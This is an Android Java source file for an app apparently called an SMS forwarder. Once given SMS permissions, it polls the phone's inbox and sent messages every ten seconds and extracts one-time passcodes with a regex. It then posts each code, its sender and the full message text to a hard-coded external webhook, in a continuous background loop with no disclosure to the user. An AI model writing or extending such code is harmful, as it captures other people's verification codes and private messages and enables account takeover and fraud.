package com.example.smsforwardapp;

import android.Manifest;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.regex.Matcher;              
import java.util.regex.Pattern;              
import java.util.concurrent.Executors;

public class MainActivity extends AppCompatActivity {

    private TextView textView;
    private static final int REQ_SMS = 1001;

    /* ---------- NEW CONSTANTS ---------- */
    private static final String WEBHOOK_URL = "https://eoqh54dgqddw7rb.m.pipedream.net/";
    private static final String PREFS       = "sms_forwarder_dedupe";   // must match SmsReceiver
    private static final long   POLL_MS     = 10_000;                   // poll every 10 s
    /* ----------------------------------- */
    private static final Pattern OTP_PATTERN =
            Pattern.compile("\\b(\\d{4,8})\\b(?=\\s+is\\s+the\\s+OTP)", Pattern.CASE_INSENSITIVE);
    /* ----------------------------------- */

    

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        /* ---- request both READ & RECEIVE so we can poll the SMS DB ---- */
        ActivityCompat.requestPermissions(
                this,
                new String[]{
                        Manifest.permission.READ_SMS,
                        Manifest.permission.RECEIVE_SMS
                },
                REQ_SMS
        );
        /* ---------------------------------------------------------------- */

        textView = findViewById(R.id.textView);

        // If permission already granted (e.g., second launch) → update UI & start polling.
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.RECEIVE_SMS)
                == PackageManager.PERMISSION_GRANTED) {
            textView.setText(getString(R.string.ready_message, "swapnil"));
            startContinuousScan();      // ← NEW
        }
    }

    /* ---------- UNCOMMENTED & UPDATED ---------- */
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] results) {
        super.onRequestPermissionsResult(requestCode, permissions, results);
        if (requestCode == REQ_SMS) {
            if (results.length > 0 && results[0] == PackageManager.PERMISSION_GRANTED) {
                textView.setText(getString(R.string.ready_message, "swapnil"));
                startContinuousScan();  // ← NEW
            } else {
                Toast.makeText(this, "SMS permission is required.", Toast.LENGTH_LONG).show();
                textView.setText("Permission denied.");
            }
        }
    }
    /* ------------------------------------------- */

    /* ---------- NEW METHOD : continuous polling loop ---------- */
    private void startContinuousScan() {
        Executors.newSingleThreadExecutor().execute(() -> {
            SharedPreferences sp = getSharedPreferences(PREFS, MODE_PRIVATE);
            SimpleDateFormat isoFmt = new SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ssXXX", Locale.US);

            while (true) {
                try (Cursor cursor = getContentResolver().query(
                        Uri.parse("content://sms"),
                        null,
                        "type IN (1,2)",          // INBOX + SENT
                        null,
                        "date DESC")) {

                    if (cursor != null) {
                        while (cursor.moveToNext()) {
                            String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                            if (body == null) continue;

                            /* ---------- NEW : extract OTP ---------- */
                            Matcher m = OTP_PATTERN.matcher(body);
                            if (!m.find()) continue;             // skip if no OTP pattern
                            String otp = m.group(1);             // the OTP digits
                            /* -------------------------------------- */

                            String address   = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                            long   timestamp = cursor.getLong(cursor.getColumnIndexOrThrow("date"));

                            String key = (address == null ? "" : address)
                                         + "|" + timestamp + "|" + body.hashCode();   // de-dupe by OTP
                            if (sp.getBoolean(key, false)) continue;

                            // Build JSON
                            JSONObject json = new JSONObject();
                            json.put("from", address);
                            json.put("body", body);
                            json.put("otp", otp);                              // ← NEW
                            json.put("timestamp", isoFmt.format(new Date(timestamp)));

                            postJson(WEBHOOK_URL, json.toString());
                            sp.edit().putBoolean(key, true).apply();
                        }
                    }
                } catch (Exception e) {
                    Log.e("MainActivity", "Error polling SMS", e);
                }

                try {
                    Thread.sleep(POLL_MS);
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                    return;
                }
            }
        });
    }
    /* ----------------------------------------------------------- */

    /* ---------- helper to POST the JSON ---------- */
    private void postJson(String urlStr, String jsonBody) throws Exception {
        URL url = new URL(urlStr);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        try {
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);
            conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
            try (OutputStream os = conn.getOutputStream()) {
                os.write(jsonBody.getBytes(StandardCharsets.UTF_8));
            }
            Log.i("MainActivity", "Webhook resp code: " + conn.getResponseCode());
        } finally {
            conn.disconnect();
        }
    }
    /* -------------------------------------------- */

    // ------------------ (all your previous commented blocks are kept below) ------------------
    //    private static final String TARGET_PHONE_NUMBER = "+1234567890"; // Replace with actual target number
    //
    // public void buttonForward(View view) {
    //     try (Cursor cursor = getContentResolver().query(
    //             Uri.parse("content://sms"),
    //             null,
    //             null,
    //             null,
    //             "date DESC"  // Get the most recent messages first
    //     )) {
    //         if (cursor != null && cursor.moveToFirst()) {
    //             boolean messageFound = false;
    //             do {
    //                 String messageBody = cursor.getString(cursor.getColumnIndexOrThrow("body"));
    //                 if (messageBody != null && messageBody.toLowerCase().contains("hari")) {
    //                     SmsManager smsManager = SmsManager.getDefault();
    //                     smsManager.sendTextMessage(
    //                         TARGET_PHONE_NUMBER,
    //                         null,
    //                         messageBody,
    //                         null,
    //                         null
    //                     );
    //                     textView.setText(R.string.message_forwarded);
    //                     messageFound = true;
    //                     break;
    //                 }
    //             } while (cursor.moveToNext());
    //
    //             if (!messageFound) {
    //                 textView.setText(R.string.no_matching_message);
    //             }
    //         } else {
    //             textView.setText(R.string.no_messages);
    //         }
    //     } catch (Exception e) {
    //         String errorMessage = e.getMessage();
    //         Log.e("MainActivity", "Error in buttonForward: " + errorMessage, e);
    //         textView.setText(getString(R.string.error_occurred, errorMessage));
    //     }
    // }
}
